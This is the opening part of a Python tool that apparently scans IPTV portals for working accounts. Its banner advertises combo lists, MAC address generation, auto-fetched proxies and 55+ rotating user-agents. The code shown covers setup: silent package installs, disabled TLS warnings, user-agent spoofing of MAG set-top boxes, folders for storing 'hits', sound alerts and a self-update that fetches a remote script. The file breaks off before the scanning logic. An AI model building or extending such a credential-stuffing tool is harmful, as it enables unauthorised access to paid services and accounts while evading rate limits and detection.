#!/usr/bin/env python3
# ALPHA_VPN_REMOVAL_V1.1_APPLIED
# ALPHA_AUTO_PATCH_V333_APPLIED on 2026-09-27T13:43:41.072407
# ALPHA_MEGA_PATCH_V334_APPLIED on 2026-10-01
# ALPHA_MEGA_PATCH_V335_APPLIED on 2026-10-01 — freeze fix, live lang, MAC OUI manual, wizard tips
# ALPHA_MEGA_PATCH_V336_APPLIED on 2026-10-01 — Turkish, MAC combos, unlimited MAC gen,
#   MAC target panel, live themes, VPN fix, auto-save servers, online combo retry
# -*- coding: utf-8 -*-
"""
═══════════════════════════════════════════════════════════════════════════════
  👑 ROYAL GOLDEN — M3U + MAC RECON SCANNER · V.3.3.6 "WAR MACHINE"
  GUI + CLI · TCP-FIRST DNS · SIDE-PANEL HUNT · AUTO COMBO · AUTO PROXY
  MAC↔M3U CONVERTER · AUTO-FETCH PROXIES · AUTO-FETCH COMBOS
  CLOUDFRONT HOST OVERRIDE · 429 RETRY · 55+ USER-AGENTS
  MAC TYPE SELECTOR (80+ OUIs) · MAC PATH PULLDOWN · RANDOM/CASCADE GEN
  SAVED SERVERS · DUAL TARGET A/B · 5 PROXY SLOTS
  LIVE THREADS/DELAY/HIT-LIMIT · LANGUAGE EN/DE/ES/AR/TR (LIVE SWITCH)
  EXPIRY FILTER · NICKNAME · HTTPS-AWARE MAC EXTRACTION
  COMPACT HITS MODE (COUNTS + COUNTRY FLAGS ONLY)
  TARGET TYPE DETECT (MAC vs XTREAM) · VIRTUAL VPN (COUNTRY TUNNEL)
  BEST-SERVER VPN · QUICKSTART WIZARD · ANIMATED DEV BANNER
  MAC COMBO TEAMS (SPARTAN/TITAN/VANGUARD) · MAC GEN TARGET PANEL
  UNLIMITED MAC GENERATOR · LIVE THEME SYSTEM (6 PALETTES) · AUTO-SAVE SERVERS
  ANTICRASH-ARMORED · THREAD-SAFE · NON-BLOCKING GUI
  DEVELOPED BY Bay: Entertainmet & PSYTRANCE · NO RETREAT, NO SURRENDER
═══════════════════════════════════════════════════════════════════════════════
"""
import os as _C
import sys
import re
import time as _time
import json as _json
import random as _random
import math as _math
import socket
import signal
import threading as _threading
import subprocess as _subprocess
import datetime as _dt
import shutil as _shutil
import collections as _collections
import queue as _queue
import pathlib as _pathlib
import platform as _platform
import struct as _struct
import wave as _wave
import traceback as _traceback

try:
    from concurrent.futures import ThreadPoolExecutor as _TPE, as_completed as _as_completed
    _HAS_FUTURES = True
except ImportError:
    _TPE = None
    _as_completed = None
    _HAS_FUTURES = False

VERSION = "7.0.0"
VERSION_DISPLAY = "V.7.0.0"
SCANNER_UPDATE_REPO = "stephen9013/ALPHA-SCANNER"
SCANNER_UPDATE_VERSION_URL = "https://raw.githubusercontent.com/stephen9013/ALPHA-SCANNER/main/version.txt"
SCANNER_UPDATE_SCRIPT_URL = "https://raw.githubusercontent.com/stephen9013/ALPHA-SCANNER/main/NEW,TEST,SCANNER.py"
SCANNER_UPDATE_ALT_URLS = [
    "https://raw.githubusercontent.com/stephen9013/ALPHA-SCANNER/master/version.txt"]
SCANNER_UPDATE_SCRIPT_ALT_URLS = [
    "https://raw.githubusercontent.com/stephen9013/ALPHA-SCANNER/master/NEW,TEST,SCANNER.py"]
PROXY_REFRESH_INTERVAL_HOURS = 6
PIP_INSTALL_TIMEOUT = 60

try:
    import faulthandler as _faulthandler
except ImportError:
    _faulthandler = None


def _crash_log_path():
    try:
        d = _C.path.dirname(_C.path.abspath(__file__))
    except (NameError, OSError, TypeError, AttributeError):
        try:
            d = _C.path.dirname(_C.path.abspath(sys.argv[0]))
        except (IndexError, OSError, TypeError, AttributeError):
            d = _C.getcwd()
    return _C.path.join(d, 'alpha_crash.log')


def _write_crash(tag, text):
    try:
        with open(_CRASH_LOG_PATH, 'a', encoding='utf-8', errors='ignore') as f:
            f.write(f"\n=== {tag} @ {_dt.datetime.now().isoformat()} ===\n")
            f.write(text)
            f.write("\n")
    except (OSError, UnicodeError, ValueError, TypeError):
        pass


_CRASH_LOG_PATH = _crash_log_path()
_CRASH_FH = None
try:
    _CRASH_FH = open(
        _CRASH_LOG_PATH,
        'a',
        buffering=1,
        encoding='utf-8',
        errors='ignore')
    if _faulthandler is not None:
        _faulthandler.enable(file=_CRASH_FH, all_threads=True)
except (OSError, ValueError, TypeError, RuntimeError):
    try:
        if _faulthandler is not None:
            _faulthandler.enable()
    except (TypeError, ValueError, OSError) as exc:
        _write_crash("MAIN-THREAD-FORMAT", f"Failed to format exception: {exc!r}")


def _sys_excepthook(etype, value, tb):
    try:
        _write_crash(
            "MAIN-THREAD",
            ''.join(
                _traceback.format_exception(
                    etype,
                    value,
                    tb)))
    except (AttributeError, TypeError, ValueError, RuntimeError) as exc:
        _write_crash("MAIN-THREAD-FORMAT", f"Failed to format exception: {exc!r}")
    try:
        sys.__excepthook__(etype, value, tb)
    except (AttributeError, RuntimeError, TypeError) as exc:
        _write_crash("MAIN-THREAD-HOOK", f"Failed to invoke sys.__excepthook__: {exc!r}")


try:
    sys.excepthook = _sys_excepthook
except (AttributeError, TypeError) as exc:
    _write_crash("MAIN-THREAD-HOOK", f"Failed to install sys.excepthook: {exc!r}")


def _thread_excepthook(args):
    try:
        tname = getattr(getattr(args, 'thread', None), 'name', '?')
        _write_crash(
            "THREAD",
            f"thread={tname}\n" +
            ''.join(
                _traceback.format_exception(
                    args.exc_type,
                    args.exc_value,
                    args.exc_traceback)))
    except (AttributeError, OSError, RuntimeError, TypeError, ValueError) as exc:
        _write_crash("THREAD-HOOK", f"Failed to format thread exception: {exc!r}")


try:
    _threading.excepthook = _thread_excepthook
except (AttributeError, TypeError) as exc:
    _write_crash("THREAD-HOOK", f"Failed to install threading.excepthook: {exc!r}")

_TERM_RESTORE_CB = [None]


def _sig_handler(signum, frame):
    try:
        cb = _TERM_RESTORE_CB[0]
        if cb:
            cb()
    except Exception:
        pass
    try:
        sys.stdout.write('\x1b[?25h\x1b[0m\n')
        sys.stdout.flush()
    except Exception:
        pass


for _sig in ('SIGINT', 'SIGTERM'):
    try:
        signal.signal(getattr(signal, _sig), _sig_handler)
    except Exception:
        pass

_REQUIRED_PKGS = [
    ('requests', 'requests>=2.28.0', (2, 28)),
    ('cloudscraper', 'cloudscraper>=1.2.71', None),
    ('socks', 'requests[socks]>=2.28.0', None)]


def _pkg_version_tuple(mod):
    try:
        v = getattr(mod, '__version__', '') or ''
        return tuple(int(x) for x in re.findall(r'\d+', v)[:3]) or (0,)
    except Exception:
        return (0,)


def _auto_install():
    if _C.environ.get('ALPHA_NO_AUTOINSTALL',
                      '').lower() in ('1', 'true', 'yes'):
        return
    try:
        _subprocess.check_call([sys.executable, '-m', 'pip', '--version'],
                               stdout=_subprocess.DEVNULL, stderr=_subprocess.DEVNULL, stdin=_subprocess.DEVNULL, timeout=10)
    except (OSError, _subprocess.SubprocessError):
        return
    to_install = []
    for imp_name, pip_spec, min_ver in _REQUIRED_PKGS:
        try:
            __import__(imp_name)
        except ImportError:
            to_install.append(pip_spec)
        except (OSError, RuntimeError, ValueError, TypeError):
            continue
    for spec in to_install:
        try:
            _subprocess.check_call([sys.executable, '-m', 'pip', 'install', '--quiet',
                                    '--disable-pip-version-check', spec],
                                   stdin=_subprocess.DEVNULL, timeout=PIP_INSTALL_TIMEOUT)
        except Exception:
            pass


try:
    _auto_install()
except Exception:
    pass

try:
    import requests as _requests
    _requests.packages.urllib3.disable_warnings()
except ImportError:
    print("[!] Missing 'requests'. pip install requests")
    sys.exit(1)
try:
    import urllib3 as _urllib3
    _urllib3.disable_warnings(_urllib3.exceptions.InsecureRequestWarning)
except Exception:
    pass
try:
    import cloudscraper as _cloudscraper
    _HAS_CLOUDSCRAPER = True
except ImportError:
    _HAS_CLOUDSCRAPER = False
    _cloudscraper = None
try:
    import socks as _socks
    _HAS_SOCKS = True
except Exception:
    _socks = None
    _HAS_SOCKS = False
try:
    import msvcrt as _msvcrt
    _HAS_MSVCRT = True
except Exception:
    _msvcrt = None
    _HAS_MSVCRT = False
try:
    import termios as _termios
    import tty as _tty
    import select as _select
    _HAS_TERMIOS = True
except Exception:
    _termios = _tty = _select = None
    _HAS_TERMIOS = False
try:
    import tkinter as _tk
    from tkinter import ttk as _ttk, filedialog as _filedialog, messagebox as _messagebox
    from tkinter import simpledialog as _simpledialog
    _HAS_TK = True
except Exception:
    _tk = _ttk = _filedialog = _messagebox = _simpledialog = None
    _HAS_TK = False
try:
    import importlib as _importlib

    _QtCore = _importlib.import_module("PySide6.QtCore")
    _QtGui = _importlib.import_module("PySide6.QtGui")
    _QtWidgets = _importlib.import_module("PySide6.QtWidgets")
    _HAS_QT = True
    _QT_BACKEND = 'PySide6'
except Exception:
    try:
        _QtCore = _importlib.import_module("PyQt5.QtCore")
        _QtGui = _importlib.import_module("PyQt5.QtGui")
        _QtWidgets = _importlib.import_module("PyQt5.QtWidgets")
        _HAS_QT = True
        _QT_BACKEND = 'PyQt5'
    except Exception:
        _QtCore = _QtGui = _QtWidgets = None
        _HAS_QT = False
        _QT_BACKEND = ''

DEFAULT_SCANNER_NAME = "👑 ❖ 𝐌𝐎𝐈𝐒𝐄𝐒 𝐈𝐒𝐀𝐈𝐀𝐇 ❖ 👑"
MOTTO = "HUNT IN SILENCE · STRIKE IN DARKNESS · VANISH IN SHADOW"
AUTHOR = "𝐌𝐎𝐈𝐒𝐄𝐒 𝐈𝐒𝐀𝐈𝐀𝐇"
AUTHOR_LINE = "Bay: Entertainmet"
AUTHOR_LINE_MIL = "  >> Bay: Entertainmet <<  "
SCANNER_USER = DEFAULT_SCANNER_NAME


def _detect_utf8():
    try:
        return 'utf' in (getattr(sys.stdout, 'encoding', '')
                         or '').lower() or True
    except Exception:
        return True


UTF8_OK = _detect_utf8()

_FLAG_STYLE_CACHE = [None]


def flag_style():
    if _FLAG_STYLE_CACHE[0] is not None:
        return _FLAG_STYLE_CACHE[0]
    forced = ''
    try:
        forced = (_C.environ.get('ALPHA_FLAGS') or '').strip().lower()
    except Exception:
        forced = ''
    if forced in ('emoji', 'flags', 'utf8', 'emojis'):
        _FLAG_STYLE_CACHE[0] = 'emoji'
        return 'emoji'
    if forced in ('text', 'ascii', 'codes', 'txt'):
        _FLAG_STYLE_CACHE[0] = 'text'
        return 'text'
    _FLAG_STYLE_CACHE[0] = 'emoji'
    return 'emoji'


def set_flag_style(style):
    try:
        s = str(style).strip().lower()
        _FLAG_STYLE_CACHE[0] = 'emoji' if s in (
            'emoji', 'flags', 'utf8') else 'text'
    except Exception:
        _FLAG_STYLE_CACHE[0] = 'text'


_SYMS_UTF8 = {'tl': '╔', 'tr': '╗', 'bl': '╚', 'br': '╝', 'h': '  # ═', 'v': '║', 'lt': '╠', 'rt': '╣',
              'd_tl': '┌', 'd_tr': '┐', 'd_bl': '└', 'd_br': '┘', 'd_h': '─', 'd_v': '│',
              'bullet': '▸', 'dot': '·', 'bar_full': '█', 'bar_empty': '░', 'bar_mid': '▓', 'bar_low': '▒',
              'shield': '⛑', 'helmet': '🪖', 'gun': '🔫', 'target': '◉', 'blip': '●', 'blip_hit': '⬤',
              'arrow_u': '▲', 'arrow_d': '▼', 'arrow_l': '◄', 'arrow_r': '►',
              'gear': '⚙', 'star': '★', 'check': '✓', 'cross': '✗', 'flag': '⚑', 'lock': '⊕',
              'radio_on': '●', 'radio_off': '○', 'crown': '♛', 'skull': '☠'}
_SYMS_ASCII = {'tl': '+', 'tr': '+', 'bl': '+', 'br': '+', 'h': '=', 'v': '|', 'lt': '+', 'rt': '+',
               'd_tl': '+', 'd_tr': '+', 'd_bl': '+', 'd_br': '+', 'd_h': '-', 'd_v': '|',
               'bullet': '>', 'dot': '.', 'bar_full': '#', 'bar_empty': '-', 'bar_mid': '=', 'bar_low': ':',
               'shield': '[*]', 'helmet': '[H]', 'gun': '[!]', 'target': '(@)', 'blip': 'o', 'blip_hit': 'O',
               'arrow_u': '^', 'arrow_d': 'v', 'arrow_l': '<', 'arrow_r': '>',
               'gear': '*', 'star': '*', 'check': '+', 'cross': 'x', 'flag': 'F', 'lock': 'X',
               'radio_on': '(o)', 'radio_off': '( )', 'crown': '*', 'skull': 'x'}
SYM = _SYMS_UTF8 if UTF8_OK else _SYMS_ASCII

BLU = '\x1b[1;94m'
DEEP = '\x1b[38;5;27m'
CYAN = '\x1b[1;96m'
SKY = '\x1b[38;5;117m'
ICE = '\x1b[38;5;159m'
GOLD = '\x1b[1;93m'
RED = '\x1b[1;91m'
GRN = '\x1b[1;92m'
WHT = '\x1b[1;97m'
DIM = '\x1b[1;90m'
RST = '\x1b[0m'
INV = '\x1b[7m'
MAG = '\x1b[1;95m'
ORG = '\x1b[38;5;208m'
LIM = '\x1b[38;5;118m'
_ANSI_RE = re.compile(r'\x1b\[[0-9;]*m')
def _vlen(s): return len(_ANSI_RE.sub('', s))
def _strip(s): return _ANSI_RE.sub('', s)


def _pad(s, w):
    try:
        vl = _vlen(s)
        if w <= 0:
            return ''
        if vl > w:
            return _strip(s)[:w]
        return s + ' ' * (w - vl)
    except Exception:
        return str(s)[:max(0, w)]


def _is_tty():
    try:
        return bool(sys.stdout.isatty())
    except Exception:
        return False


IS_TTY = _is_tty()

_ENV = [None]


def detect_env():
    if _ENV[0] is not None:
        return _ENV[0]
    try:
        prefix = _C.environ.get('PREFIX') or ''
        home = _C.environ.get('HOME') or ''
        if 'com.termux' in prefix or 'com.termux' in home:
            _ENV[0] = 'termux'
        elif _C.name == 'nt':
            _ENV[0] = 'windows'
        elif 'ANDROID_ROOT' in _C.environ or 'ANDROID_DATA' in _C.environ:
            _ENV[0] = 'android'
        else:
            _ENV[0] = 'linux'
    except Exception:
        _ENV[0] = 'unknown'
    return _ENV[0]


def _is_mobile_env(): return detect_env() in (
    'termux', 'android', 'qpython', 'pydroid')


def _device_class():
    e = detect_env()
    return {'windows': 'WINDOWS PC', 'linux': 'LINUX PC'}.get(e, e.upper())


def detect_screen_size():
    w = h = None
    try:
        sz = _shutil.get_terminal_size(fallback=(0, 0))
        if sz.columns > 0 and sz.lines > 0:
            w, h = sz.columns, sz.lines
    except Exception:
        pass
    if not w or w < 20:
        if detect_env() == 'windows':
            w, h = 120, 40
        else:
            w, h = 100, 30
    if not h or h < 10:
        h = 34
    return max(24, int(w)), max(12, int(h))


_SCREEN = [None]


def screen_cols():
    if _SCREEN[0] is None:
        try:
            _SCREEN[0] = detect_screen_size()
        except Exception:
            _SCREEN[0] = (80, 24)
    return _SCREEN[0][0]


def screen_rows():
    if _SCREEN[0] is None:
        try:
            _SCREEN[0] = detect_screen_size()
        except Exception:
            _SCREEN[0] = (80, 24)
    return _SCREEN[0][1]


def _layout_tier():
    w, h = screen_cols(), screen_rows()
    if w < 66 or h < 20:
        return 'micro'
    if w < 96 or h < 26:
        return 'compact'
    return 'full'


def _refresh_interval():
    tier = _layout_tier()
    if tier == 'micro':
        return 0.85
    if tier == 'compact':
        return 0.55
    return 0.25


def term_width(default=100):
    try:
        w = screen_cols()
    except Exception:
        w = default
    return max(24, min(200, w))


USER_AGENTS = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Linux; Android 13) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/122.0.0.0 Mobile Safari/537.36",
    "Mozilla/5.0 (SMART-TV; LINUX; Tizen 6.0) AppleWebKit/537.36 SamsungBrowser/2.2 Chrome/76.0.3809.146 TV Safari/537.36",
    "IPTVSmarters/1.0 (Linux; Android 12; SM-G991B) IPTVSmartersPlayer",
    "VLC/3.0.18 LibVLC/3.0.18", "Lavf/58.29.100", "okhttp/4.9.3"]
IPTV_MAG_UAS = [
    "Mozilla/5.0 (QtEmbedded; U; Linux; C) AppleWebKit/533.3 (KHTML, like Gecko) MAG522 stbapp ver: 4 rev: 3020 Mobile Safari/533.3",
    "Mozilla/5.0 (QtEmbedded; U; Linux; C) AppleWebKit/533.3 (KHTML, like Gecko) MAG200 stbapp ver: 2 rev: 250 Safari/533.3",
    "Mozilla/5.0 (QtEmbedded; U; Linux; C) AppleWebKit/533.3 (KHTML, like Gecko) MAG254 stbapp ver: 3 rev: 350 Safari/533.3",
    "Mozilla/5.0 (QtEmbedded; U; Linux; C) AppleWebKit/533.3 (KHTML, like Gecko) MAG420 stbapp ver: 5 rev: 500 Safari/533.3"]
IPTV_APP_UAS = [
    "IPTV Smarters Pro/1.1.9.1",
    "HLS Client/2.0 (Linux;Android 10)",
    "Dart/3.11 (dart:io)",
    "smart-tv"]
IPTV_DEVICE_UAS = [
    "Mozilla/5.0 (Web0S; Linux/SmartTV) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/146.0.0.0 Safari/537.36",
    "Mozilla/5.0 (PlayStation 5; 8.00) AppleWebKit/605.1.15 Version/18.0 Safari/605.1.15",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 18_3 like Mac OS X) AppleWebKit/605.1.15 Version/18.3 Mobile/15E148 Safari/604.1",
    "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/146.0.0.0 Safari/537.36",
    "okhttp/3.14.9", "VLC/3.0.0-git LibVLC/3.0.0-git"]
USER_AGENTS.extend(IPTV_MAG_UAS + IPTV_APP_UAS + IPTV_DEVICE_UAS)
USER_AGENTS.extend([
    "AppleTV11,1/11.1",
    "Mozilla/5.0 (PlayStation Vita 3.61) AppleWebKit/537.73 (KHTML, like Gecko) Silk/3.2",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/146.0.0.0 Safari/537.36 Edg/146.0.0.0",
    "Mozilla/5.0 (Linux; Android 14; SM-G998B) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/146.0.0.0 Mobile Safari/537.36",
    "Mozilla/5.0 (Series40; Nokia305/05.92; Profile/MIDP-2.1 Configuration/CLDC-1.1) U; ru; Nokia305) AppleWebKit/533.4 (KHTML, like Gecko) Safari/533.4",
    "Mozilla/5.0 (Linux; Android 12; SM-T970) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/146.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Xbox; Xbox One; Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/146.0.0.0 Safari/537.36 Edge/44.18363.8131",
    "Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/146.0.0.0 Mobile Safari/537.36",
    "Dalvik/2.1.0 (Linux; U; Android 12; SM-S938U Build/6784a65.0)",
    "okhttp/4.9.0",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:135.0) Gecko/20100101 Firefox/135.0",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.0 Safari/605.1.15",
    "Mozilla/5.0 (Linux; Android 15; SM-S938B) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/146.0.0.0 Mobile Safari/537.36",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/146.0.0.0 Safari/537.36",
    "Mozilla/5.0 (PlayStation 5; 8.00) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/18.0 Safari/605.1.15",
])
CLOUDFRONT_HOST_OVERRIDE = "d1om9znyumzhxf.cloudfront.net"
SQUID_COOKIE = "Server: squid/3.5.27"
SECPROTO_TLS12 = "TLS12"
def _ua(): return _random.choice(USER_AGENTS)


def _headers():
    return {'User-Agent': _ua(),
            'Accept': 'application/json,application/javascript,text/javascript,text/html,*/*;q=0.8',
            'Accept-Encoding': 'gzip, deflate', 'Accept-Language': 'en-US,en;q=0.9', 'Connection': 'keep-alive'}


def url_encode(s):
    try:
        from urllib.parse import quote as _q
        return _q(str(s), safe='')
    except Exception:
        return str(s)


def translate_expire(val):
    s = str(val).strip() if val is not None else ''
    if s in ('', '0', 'none', 'null', 'false', 'False'):
        return 'LIFETIME'
    try:
        n = int(float(s))
        if n <= 0:
            return 'LIFETIME'
    except Exception:
        return s
    return s


def _left_days(exp_val):
    try:
        s = str(exp_val).strip()
        if not s or s.lower() in ('none', 'null', 'false', '0', 'lifetime'):
            return 'LIFETIME'
        n = int(float(s))
        if n <= 0:
            return 'LIFETIME'
        now = int(_time.time())
        if n < now:
            return 'EXPIRED'
        return str(max(0, (n - now) // 86400))
    except Exception:
        return '-'


EXTRA_FLAG_REPLACEMENTS = [(' DE ', '🇩🇪'), (' TR ', '🇹🇷'), (' NL ', '🇳🇱'), (' AT ', '🇦🇹'),
                           (' CH ', '🇨🇭'), (' IT ', '🇮🇹'), (' BE ',
                                                            '🇧🇪'), (' FR ', '🇫🇷'), (' GR ', '🇬🇷'),
                           (' FI ', '🇫🇮'), (' DK ', '🇩🇰'), (' CZ ',
                                                            '🇨🇿'), (' UK ', '🇬🇧'), (' ES ', '🇪🇸'),
                           (' PL ', '🇵🇱'), (' HR ', '🇭🇷'), (' AZ ', '🇦🇿'), (' RU ', '🇷🇺'), (' XXX ', '🔞'), (' ADULT ', '🔞')]


def apply_extra_flag_replacements(text):
    if not text:
        return text
    out = str(text)
    for needle, flag in EXTRA_FLAG_REPLACEMENTS:
        try:
            out = out.replace(needle, flag + ' ')
        except Exception:
            pass
    return out


def _writable(p):
    try:
        return bool(p) and _C.path.isdir(p) and _C.access(p, 2)
    except Exception:
        return False


def storage_root():
    env = detect_env()
    try:
        home = _C.environ.get('HOME') or _C.path.expanduser('~') or ''
    except Exception:
        home = ''
    if env == 'windows':
        up = _C.environ.get('USERPROFILE') or home
        desktop = _C.path.join(up, 'Desktop')
        if _C.path.isdir(desktop):
            return desktop
        cands = [
            _C.path.join(
                up,
                'Documents') if up else '',
            up,
            _C.path.expanduser('~'),
            '.']
    else:
        desktop = _C.path.join(home, 'Desktop')
        if _C.path.isdir(desktop):
            return desktop
        cands = [home, '.']
    for c in cands:
        if c and _writable(c):
            return c
    return '.'


def _mk(p):
    try:
        _C.makedirs(p, exist_ok=True)
    except Exception:
        pass
    return p


def base_dir():
    env = detect_env()
    root = storage_root()
    base = _C.path.join(
        root,
        'Moises,Isaiah,Advanced,Pack',
        'ALPHA_TEAM_BATTALION')
    return _mk(base)


def combo_dir(): return _mk(_C.path.join(base_dir(), 'combo'))
def hits_dir(): return _mk(_C.path.join(base_dir(), 'hits'))
def mac_hits_dir(): return _mk(_C.path.join(base_dir(), 'Mac Hits'))
def proxy_dir(): return _mk(_C.path.join(base_dir(), 'proxy'))
def sounds_dir(): return _mk(_C.path.join(base_dir(), 'sounds'))
def online_combo_dir(): return _mk(_C.path.join(base_dir(), 'online_combo'))
def error_dir(): return _mk(_C.path.join(base_dir(), 'errors'))
def side_panels_dir(): return _mk(_C.path.join(base_dir(), 'Side Panels'))
def update_dir(): return _mk(_C.path.join(base_dir(), 'updates'))


def custom_proxy_file(): return _C.path.join(
    proxy_dir(), 'custom_mixed_proxies.txt')
def validated_proxy_file(): return _C.path.join(
    proxy_dir(), 'validated_proxies.txt')


def converted_dir(): return _mk(_C.path.join(base_dir(), 'converted'))


_PID = _C.getpid()
_SCRIPT_PATH = None
try:
    _SCRIPT_PATH = _C.path.abspath(__file__)
except Exception:
    _SCRIPT_PATH = None

# ── SOUND SYSTEM ──
try:
    HIT_SOUND_FILE = _C.path.join(sounds_dir(), "hit_sound.mp3")
except Exception:
    HIT_SOUND_FILE = ""
try:
    STARTUP_SOUND_FILE = _C.path.join(sounds_dir(), "startup_orders.mp3")
except Exception:
    STARTUP_SOUND_FILE = ""
try:
    ABORT_SOUND_FILE = _C.path.join(sounds_dir(), "abort_beep.wav")
except Exception:
    ABORT_SOUND_FILE = ""
try:
    RADAR_BEEP_FILE = _C.path.join(sounds_dir(), "radar_beep.wav")
except Exception:
    RADAR_BEEP_FILE = ""
try:
    HIT_BEEP_FILE = _C.path.join(sounds_dir(), "hit_beep.wav")
except Exception:
    HIT_BEEP_FILE = ""
try:
    HIT_FAST_WAV = _C.path.join(sounds_dir(), "hit_fast.wav")
except Exception:
    HIT_FAST_WAV = ""
# ── V6 SOUND FIX: new distinct audio files, cannot be shadowed by old cache ──
try:
    V6_STARTUP_WAV = _C.path.join(sounds_dir(), "startup_v6.wav")
except Exception:
    V6_STARTUP_WAV = ""
try:
    V6_HIT_WAV = _C.path.join(sounds_dir(), "hit_v6.wav")
except Exception:
    V6_HIT_WAV = ""
HIT_SOUND_URL = "https://cdn.pixabay.com/download/audio/2024/03/25/audio_5c9e2b8f1a.mp3?filename=metal-hit-259925.mp3"
STARTUP_SOUND_URL = "https://cdn.pixabay.com/download/audio/2024/10/15/audio_7d4c2e9b3a.mp3?filename=cinematic-rise-261044.mp3"
try:
    CUSTOM_HIT_FILE = _C.path.join(sounds_dir(), "custom_hit.mp3")
except Exception:
    CUSTOM_HIT_FILE = ""
try:
    CUSTOM_STARTUP_FILE = _C.path.join(sounds_dir(), "custom_startup.mp3")
except Exception:
    CUSTOM_STARTUP_FILE = ""
STARTUP_SOUND_ALTERNATES = [
    "https://cdn.pixabay.com/download/audio/2024/05/20/audio_9f3a1c8d2e.mp3?filename=epic-intro-220310.mp3",
    "https://cdn.pixabay.com/download/audio/2024/08/02/audio_3b8d4e6a1f.mp3?filename=dark-impact-233458.mp3"]
STARTUP_SOUND_DOWNLOADED = False
SOUND_QUEUE = _queue.Queue(maxsize=8)
SOUND_WORKER_THREAD = None
SOUND_DOWNLOADED = False
SOUND_PLAY_ENABLED = True
SOUND_PLAYER_AVAILABLE = False


def _check_sound_player():
    global SOUND_PLAYER_AVAILABLE
    try:
        if _platform.system() == 'Windows':
            SOUND_PLAYER_AVAILABLE = True
            return True
        for p in ('mpv', 'vlc', 'ffplay', 'aplay', 'play', 'afplay'):
            try:
                if _shutil.which(p):
                    SOUND_PLAYER_AVAILABLE = True
                    return True
            except Exception:
                pass
        SOUND_PLAYER_AVAILABLE = False
        return False
    except Exception:
        SOUND_PLAYER_AVAILABLE = True
        return True


def _play_now_async(path):
    if not path or not _C.path.exists(path):
        return

    def _do():
        try:
            if _platform.system() == 'Windows':
                if path.lower().endswith('.wav'):
                    try:
                        import winsound
                        winsound.PlaySound(
                            path, winsound.SND_FILENAME | winsound.SND_ASYNC | winsound.SND_NODEFAULT)
                        return
                    except Exception:
                        pass
                try:
                    abs_p = _pathlib.Path(path).resolve()
                    uri = abs_p.as_uri()
                    ps = ('Add-Type -AssemblyName presentationCore;'
                          '$p = New-Object System.Windows.Media.MediaPlayer;$p.Volume = 0.95;'
                          f'$p.Open([uri]"{uri}");'
                          'Start-Sleep -Milliseconds 250;'
                          '$p.Play();Start-Sleep -Seconds 6;'
                          'try{$p.Stop()}catch{};try{$p.Close()}catch{}')
                    si = _subprocess.STARTUPINFO()
                    si.dwFlags |= _subprocess.STARTF_USESHOWWINDOW
                    si.wShowWindow = 0
                    _subprocess.Popen(['powershell', '-NoProfile', '-WindowStyle', 'Hidden', '-Command', ps],
                                      startupinfo=si, stdout=_subprocess.DEVNULL, stderr=_subprocess.DEVNULL,
                                      stdin=_subprocess.DEVNULL, creationflags=getattr(_subprocess, 'CREATE_NO_WINDOW', 0))
                    return
                except Exception:
                    pass
                try:
                    import winsound
                    winsound.PlaySound(
                        path, winsound.SND_FILENAME | winsound.SND_ASYNC | winsound.SND_NODEFAULT)
                except Exception:
                    pass
                return
            for player in ('mpv', 'vlc', 'ffplay', 'aplay', 'play', 'afplay'):
                try:
                    exe = _shutil.which(player)
                    if not exe:
                        continue
                    args = [exe]
                    if player == 'mpv':
                        args += ['--really-quiet', '--no-video', path]
                    elif player == 'vlc':
                        args += ['-I', 'dummy', '--play-and-exit', path]
                    elif player == 'ffplay':
                        args += ['-nodisp', '-autoexit',
                                 '-loglevel', 'quiet', path]
                    else:
                        args += [path]
                    _subprocess.Popen(args, stdout=_subprocess.DEVNULL, stderr=_subprocess.DEVNULL,
                                      stdin=_subprocess.DEVNULL)
                    return
                except Exception:
                    continue
        except Exception:
            pass
    try:
        _threading.Thread(target=_do, daemon=True, name="instant-snd").start()
    except Exception:
        pass


def _play_sound_windows(sf):
    _play_now_async(sf)
    return True


def _play_sound_unix(sf):
    for player in ('mpv', 'vlc', 'ffplay', 'aplay', 'play', 'afplay'):
        try:
            p = _shutil.which(player)
        except Exception:
            p = None
        if not p:
            continue
        try:
            if player == 'mpv':
                _subprocess.Popen([p,
                                   '--really-quiet',
                                   '--no-video',
                                   sf],
                                  stdout=_subprocess.DEVNULL,
                                  stderr=_subprocess.DEVNULL,
                                  stdin=_subprocess.DEVNULL)
            elif player in ('vlc', 'cvlc'):
                _subprocess.Popen([p,
                                   '-I',
                                   'dummy',
                                   '--play-and-exit',
                                   sf],
                                  stdout=_subprocess.DEVNULL,
                                  stderr=_subprocess.DEVNULL,
                                  stdin=_subprocess.DEVNULL)
            elif player == 'ffplay':
                _subprocess.Popen([p,
                                   '-nodisp',
                                   '-autoexit',
                                   '-loglevel',
                                   'quiet',
                                   sf],
                                  stdout=_subprocess.DEVNULL,
                                  stderr=_subprocess.DEVNULL,
                                  stdin=_subprocess.DEVNULL)
            else:
                _subprocess.Popen([p,
                                   sf],
                                  stdout=_subprocess.DEVNULL,
                                  stderr=_subprocess.DEVNULL,
                                  stdin=_subprocess.DEVNULL)
            return True
        except Exception:
            continue
    return False


def _sound_worker():
    while True:
        try:
            try:
                sf = SOUND_QUEUE.get(timeout=0.1)
            except _queue.Empty:
                _time.sleep(0.05)
                continue
            if not sf:
                continue
            try:
                if not _C.path.exists(sf):
                    continue
            except Exception:
                continue
            try:
                if _platform.system() == 'Windows':
